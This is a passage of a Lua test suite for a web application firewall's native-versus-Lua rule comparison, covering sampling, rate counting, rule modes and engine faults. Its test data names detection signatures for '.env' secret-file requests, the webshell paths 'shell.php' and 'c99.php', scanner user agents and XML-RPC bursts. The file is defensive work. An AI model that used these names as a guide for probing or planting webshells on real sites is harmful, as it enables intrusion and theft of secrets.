  for _ = 1, 8 do if ask(copy(HIT[512][1]), { hits = { { 512, "AUTH_WP_XMLRPC_POST_BURST", "" } } }) then kept = kept + 1 end end
  check(kept > 0 and (req._sum.error or 0) == 0, "no count in the engine: the Lua's, " .. kept)

  -- every mode that check() acts on is one here
  for _, mode in ipairs({ "logonly", "challenge", "challenge_v2", "challenge_click", "block" }) do
    check(waf.set_rule(NAME[10013], mode) and req.ON[mode], "a mode this module does not know: " .. mode)
  end
  -- 10042 at challenge_click is on: 10011's mark, which counts only without it, is none
  only(10042)
  waf.set_rule(NAME[10042], "challenge_click")
  waf.set_rule(NAME[10011], "block")
  fresh()
  do
    local _, reason, _, action = ask(copy(HIT[10042][1]), { hits = { { 10011, "DESYNC", "", 1 }, { 10042, HIT[10042][2], "" } } })
    check(action == "challenge_click" and counts(10011) == "", "10042 at challenge_click: " .. tostring(reason) .. " " .. tostring(action) .. " " .. counts(10011))
  end


  -- one request with a hit in 16 is compared, and there the twin decides; a rule that counts
  -- counts on it too
  set_only({ 10013, 512 })
  fresh()
  local n, seen = #logged, {}
  for i = 1, 34 do
    if not ask({ uri = "/a", headers = { ["user-agent"] = BROWSER } }, { hits = { MOCK } }) then seen[#seen + 1] = i end
  end
  check(table.concat(seen, ",") == "16,32" and counts(10013) == "native_only2 decided32", "the sample of hits: " .. table.concat(seen, ",") .. " " .. counts(10013))
  check(#lines("kind=waf_parity rule=10013 lua=- native=MOCK_DATA ", n) == 2, "a line for each")
  fresh()
  for _ = 1, 32 do ask(copy(HIT[512][1]), { hits = { { 512, "AUTH_WP_XMLRPC_POST_BURST", "" } } }) end
  check(rated[next(rated) == "n" and next(rated, "n") or next(rated)] == 32 and counts(512) == "decided32", "each one counted: " .. counts(512))
  -- the engine cannot count (no store, no room for the client): the Lua does
  for _, no in ipairs({ -1, -2, -3 }) do
    for _, id in ipairs({ 501, 502, 512 }) do
      only(id)
      rate_says = nil
      fresh()
      rate_says = no
      local first
      for i = 1, 40 do
        if ask(copy(HIT[id][1]), { hits = { { id, HIT[id][2], "", HIT[id][5] } } }) and not first then first = i end
      end
      sources("lua")
      fresh()
      local want
      for i = 1, 40 do if ask(copy(HIT[id][1]), {}) and not want then want = i end end
      sources("native")
      check(want and first == want, id .. " with no count (" .. no .. "): the Lua's, at " .. tostring(want) .. ": " .. tostring(first))
    end
  end
  rate_says = nil

  -- one clean answer in 64 runs the twins as well
  sources("native")
  set_only({ 10013 })
  fresh()
  n = #logged
  local at = {}
  for i = 1, 130 do if ask(E(), {}) then at[#at + 1] = i end end
  check(table.concat(at, ",") == "64,128" and counts(10013) == "lua_only2" and req._sum.spared == 128 and req._sum.asked == 130,
    "the sample: " .. table.concat(at, ",") .. ", " .. counts(10013))
  check(#lines("kind=waf_request_native", n) == 1, "the rules spared, once")
  -- and it is the clean ones that are counted
  fresh()
  at = {}
  for i = 1, 130 do if ask(E(), i % 2 == 1 and { nr = { 10013 } } or {}) and i % 2 == 0 then at[#at + 1] = i end end
  check(table.concat(at, ",") == "128", "the sample, of the clean: " .. table.concat(at, ","))

  -- hits that a gate of the Lua's sets aside are none
  fresh()
  set_only({ 10013 })
  local low = { hits = { { 201, "UA_CURL", "curl", 2 } } }
  check(not ask(E(), low) and req._sum.spared == 1 and req._sum.clean == 1, "a score below the threshold")
  low.hits[2] = { 10006, "UA_X", "x" }
  check(not ask(E(), low) and req._sum.spared == 1 and req._sum.decided == 1, "and beside a hit of a rule that is off")


  -- 614: a rule that acts could not be asked, and the engine says it was the request
  fresh()
  set_only({ 10013 })
  waf.set_rule(NAME[10013], "block")
  waf.set_rule("rule_unanswered", "challenge_v2")
  local function unread(answer, more)
    local c = { uri = "/x", headers = {} }
    for k, v in pairs(more or {}) do c[k] = v end
    local _, reason, _, action, _, id = ask(c, answer)
    return reason and id .. " " .. reason .. " " .. action or ""
  end
  local SPENT = { hits = { { 614, "BUDGET", "301,10013", 2 } }, nr = { 10013, 301 } }
  check(unread(SPENT) == "614 WAF_UNREAD:BUDGET challenge_v2", "614: " .. unread(SPENT))
  check(unread({ hits = { { 614, "FAULT", "10013", 1 } }, nr = { 10013 } }) == "614 WAF_UNREAD:FAULT challenge_v2", "614: a fault")
  check(unread({ nr = { 10013, 301 } }) == "", "no word of the engine's: no hit")
  check(unread(SPENT, { skip_rule_ids = { [10013] = true } }) == "", "the one that acts is excluded")
  check(unread({ hits = { { 614, "BUDGET", "301", 2 } }, nr = { 10013, 301 } }) == "614 WAF_UNREAD:BUDGET challenge_v2", "more than are named")
  check(unread({ hits = { { 614, "BUDGET", "301", 1 } }, nr = { 10013, 301 } }) == "", "10013 is not of them")
  waf.set_rule(NAME[10013], "logonly")
  check(unread(SPENT) == "", "the rules log only on this node")

  -- another limit here than the engine's: those that read to it keep their twins
  local len = cfg.uri_scan_len
  cfg.uri_scan_len = 4096
  fresh()
  n = #logged
  set_only({ 101, 10013 })
  check(lua_says(101, {}) and not lua_says(10013, {}), "another uri_scan_len")
  l = start_line(n)
  check(l:find("kept=101,103,301,", 1, true) and not l:match("kept=.*"):find("[=,]10013"), "another uri_scan_len: " .. l)
  cfg.uri_scan_len = len

  -- a check that raises is no comparison, and no engine is no native
  fresh()
  req._set(nil)
  n = #logged
  check(lua_says(10013, {}) and lua_says(10013, {}), "without the engine")
  check(#lines("kind=waf_request_native", n) == 1 and start_line(n) == "spared=- kept=" .. table.concat(IDS, ",")
    .. " not_run=104,336,410,413,602,612", "without the engine, the line: " .. start_line(n))
  cfg.native_source = "lua"
  fresh()
  check(lua_says(10013, {}) and calls == 0, "every rule the Lua's")
  cfg.native_source = was
  check(next(req.NONE) == nil, "what spares nothing is empty")
end

-- ── The rules without a Lua twin (ALONE) ─────────────────────────────────────
do
  local gone = {}
  for id in pairs(req.ALONE) do gone[#gone + 1] = id end
  table.sort(gone)
  -- the engine's tag, value; the reason
  local SAYS = {
    [104] = { "ENV", ".env", "WAF_SECRET_FILE:ENV" }, [336] = { "UA_NEMESIIS", "nemesiis", "WAF_SCANNER_UA:UA_NEMESIIS" },
    [410] = { "PATH", "shell.php", "WAF_WEBSHELL:PATH:shell.php" }, [413] = { "PATH", "c99.php", "WAF_WEBSHELL:PATH:c99.php" },
    [602] = { "IP_HOST", "192.0.2.7", "WAF_IP_HOST" },
    [612] = { "NO_FETCH_META_NO_ACCEPT_LANG", "", "WAF_FETCH_METADATA:NO_FETCH_META_NO_ACCEPT_LANG" },
  }
  local was = cfg.native_source
  local function start(loaded)
    req._set(engine, loaded or function() return 1 end, function() return "the request" end, rate)
    rated, dict = {}, new_dict()
    calls, now = 0, now + 60000
  end
  for _, src in ipairs({ "native", "shadow", "lua", "the word lua" }) do
    if src == "the word lua" then cfg.native_source = "lua"
    else
      cfg.native_source = {}
      for id in pairs(req.RULES) do cfg.native_source[id] = src end
    end
    for _, id in ipairs(gone) do
      local t = SAYS[id]
      check(t and NAME[id] and req.RULES[id], "rule " .. id .. " has a case here")
      set_only({ id })
      waf.set_rule(NAME[id], "block")
      start()
      local at = "rule " .. id .. ", others at " .. src .. ": "
      -- every request, the compared ones among them (one with a hit in HIT_SAMPLE)
      local n, other = 0, 0
      for _ = 1, 40 do
        local hit, r, _, action, _, rid = ask({ uri = "/x" }, { hits = { { id, t[1], t[2] } } })
        if hit and r == t[3] and rid == id and action == (t[1]:find("IN_APP") and "logonly" or "block") then n = n + 1 else other = r end
      end
      check(n == 40 and counts(id) == "decided40", at .. n .. " of 40, " .. counts(id) .. " " .. tostring(other))
      check(#lines("kind=waf_parity rule=" .. id .. " ") == 0, at .. "nothing to compare it with")
      -- and nothing else says it
      check(not ask({ uri = "/x" }, {}), at .. "no hit")
      check(not ask({ uri = "/x" }, { nr = { id } }) and counts(id) == "nr1 decided40", at .. "not reported: " .. counts(id))
      for _, a in ipairs({ { ret = -1 }, { ret = -2 }, { raise = "x" } }) do check(not ask({ uri = "/x" }, a), at .. "no answer") end
      local more = { hits = { { id, t[1], t[2] } } }
      check(not ask({ uri = "/x", skip_rule_ids = { [id] = true } }, more), at .. "excluded")
      check((ask({ uri = "/x", critical_only = true }, more) == true) == (id == 410 or id == 413), at .. "its owner's switch")
      waf.set_rule(NAME[id], "disabled")
      check(not ask({ uri = "/x" }, more), at .. "switched off here")
      start(function() return 0 end)
      waf.set_rule(NAME[id], "block")
      check(not ask({ uri = "/x" }, {}), at .. "not loaded")
    end
  end
  -- the line that says what this worker has
  cfg.native_source = {}
  for id in pairs(req.RULES) do cfg.native_source[id] = "native" end
  local n = #logged
  start(function(_, _, id) return id ~= 104 and 1 or 0 end)
  ask({ uri = "/x" }, {})
  local l = lines("kind=waf_request_native", n)[1] or ""
  check(l:find(" kept=- alone=336,410,413,602,612 not_run=104", 1, true), "alone=: " .. l:match("kept=.*"))
  -- a missing one is not compared, and says nothing
  start(function(_, _, id) return id ~= 410 and 1 or 0 end)
  set_only({ 410, 413 })
  waf.set_rule(NAME[413], "block")
  local _, r = ask({ uri = "/x" }, { hits = { { 413, "PATH", "c99.php" } } })
  check(r == "WAF_WEBSHELL:PATH:c99.php", "413 without 410: " .. tostring(r))
  -- 410 not reported beside 413's hit: that one stands
  start()
  _, r = ask({ uri = "/x" }, { hits = { { 413, "PATH", "c99.php" } }, nr = { 410 } })
  check(r == "WAF_WEBSHELL:PATH:c99.php", "413 beside a 410 not reported: " .. tostring(r))

  -- What stands behind them: 614 where the request brought it about, a count and a line where
  -- it is ours; whatever the others' source is.
  local d, shared = new_dict(), ngx.shared
  ngx.shared = { cfm_metrics = d }
  waf._native_set_loaded(function() return 1 end, function() return 18 end) -- it has 614
  local function silent() return d.get(d, "wafsilent|rules|" .. math.floor(now / 3600)) or 0 end
  for _, src in ipairs({ "native", "shadow", "lua", "the word lua" }) do
    if src == "the word lua" then cfg.native_source = "lua"
    else
      cfg.native_source = {}
      for id in pairs(req.RULES) do cfg.native_source[id] = src end
    end
    for _, id in ipairs(gone) do
      set_only({ id })
      waf.set_rule(NAME[id], "block")
      waf.set_rule("rule_unanswered", "challenge_v2")
      start()
      now = now + 7200
      local at = "rule " .. id .. ", others at " .. src .. ": "
      local _, r, _, action = ask({ uri = "/x" }, { hits = { { 614, "BUDGET", tostring(id), 1 } }, nr = { id } })
      check(r == "WAF_UNREAD:BUDGET" and action == "challenge_v2" and silent() == 0, at .. "too much to read: " .. tostring(r))
      check(not ask({ uri = "/x", skip_rule_ids = { [id] = true } }, { hits = { { 614, "BUDGET", tostring(id), 1 } }, nr = { id } }),
        at .. "too much to read, and excluded")
      local n = #logged
      d.set(d, "wafsilent_log|rules", nil)
      check(not ask({ uri = "/x" }, { nr = { id } }) and silent() == 1
        and #lines("kind=waf_no_answer what=rules why=nr=" .. id .. " ", n) == 1, at .. "given up: " .. silent())
    end
  end
  waf.set_rule("rule_unanswered", "disabled")
  waf._native_set_loaded(nil)
  ngx.shared = shared
  -- errors of the comparison end the comparison, not the question
  cfg.native_source = {}
  for id in pairs(req.RULES) do cfg.native_source[id] = "native" end
  start()
  set_only({ 104 })
  waf.set_rule(NAME[104], "block")
  ask({ uri = "/a" }, {})
  local over = setmetatable({}, { __index = function(_, k) if k == "host" then error("boom") end end })
  for _ = 1, 5 do req.settle({ hits = setmetatable({}, { __index = function() error("boom") end }), nr = {} }, over, over) end
  check(ask({ uri = "/x" }, { hits = { { 104, "ENV", ".env" } } }), "after errors of the comparison")

  -- a block ends the check where it stands: 602's is early, the held ones' late
  set_only({ 602, 413, 104 })
  for _, id in ipairs({ 602, 413, 104 }) do waf.set_rule(NAME[id], "block") end
  local all = { hits = { { 104, "ENV", ".env" }, { 413, "PATH", "c99.php" }, { 602, "IP_HOST", "192.0.2.7" } } }
  local function hits_of(more)
    for id, m in pairs(more or {}) do waf.set_rule(NAME[id], m) end
    local _, _, _, _, hits, rid = ask({ uri = "/x" }, all)
    local out = {}
    for _, h in ipairs(hits) do out[#out + 1] = h.waf_rule_id end
    return rid .. ": " .. table.concat(out, ",")
  end
  check(hits_of() == "602: 602", "602's block ends the check: " .. hits_of())
  -- 104 is held: an armed block on the same request keeps the headline, and the ban
  check(hits_of({ [602] = "logonly" }) == "413: 602,413", "413 in front of 104: " .. hits_of())
  check(hits_of({ [413] = "logonly" }) == "104: 602,413,104", "104 alone: " .. hits_of())

  -- 612's tag of a person in an app is only logged, whatever the rule does
  set_only({ 612 })
  waf.set_rule(NAME[612], "block")
  for tag, want in pairs({ NO_FETCH_META_IN_APP = "logonly", NO_FETCH_META_GFE = "block" }) do
    local _, _, _, a = ask({ uri = "/" }, { hits = { { 612, tag, "" } } })
    check(a == want, "612 " .. tag .. ": " .. tostring(a))
  end

  -- 104: cPanel's web disk is known by its host, here only; and only as cPanel routes it
  set_only({ 104 })
  local reach, known = true, true
  local env = { hits = { { 104, "ENV", ".env" } } }
  local function disk(host) return (ask({ uri = "/public_html/.env", host = host }, env)) end
  package.loaded["cfm_panel_hosts"] = { is_proxy_panel_host = function(h) return known and h == "cpanel.a.gr" end,
                                        proxy_hosts_reach_panel = function() return reach end }
  check(not disk("webdisk.a.gr") and not disk("WebDisk.A.gr"), "a file on the owner's web disk")
  check(disk("webdisk.other.gr") and disk("a.gr"), "a host that is none")
  reach = false
  check(disk("webdisk.a.gr"), "a web disk that cPanel does not route: a made-up Host")
  package.loaded["cfm_panel_hosts"] = nil
  package.preload["cfm_panel_hosts"] = function() error("absent") end
  check(disk("webdisk.a.gr"), "nobody to ask")
  package.preload["cfm_panel_hosts"] = nil
  cfg.native_source = was
end

if fails > 0 then
  io.stderr:write(fails .. " failure(s)\n")
  os.exit(1)
end
print("cfm_waf_native_request_test: ok")
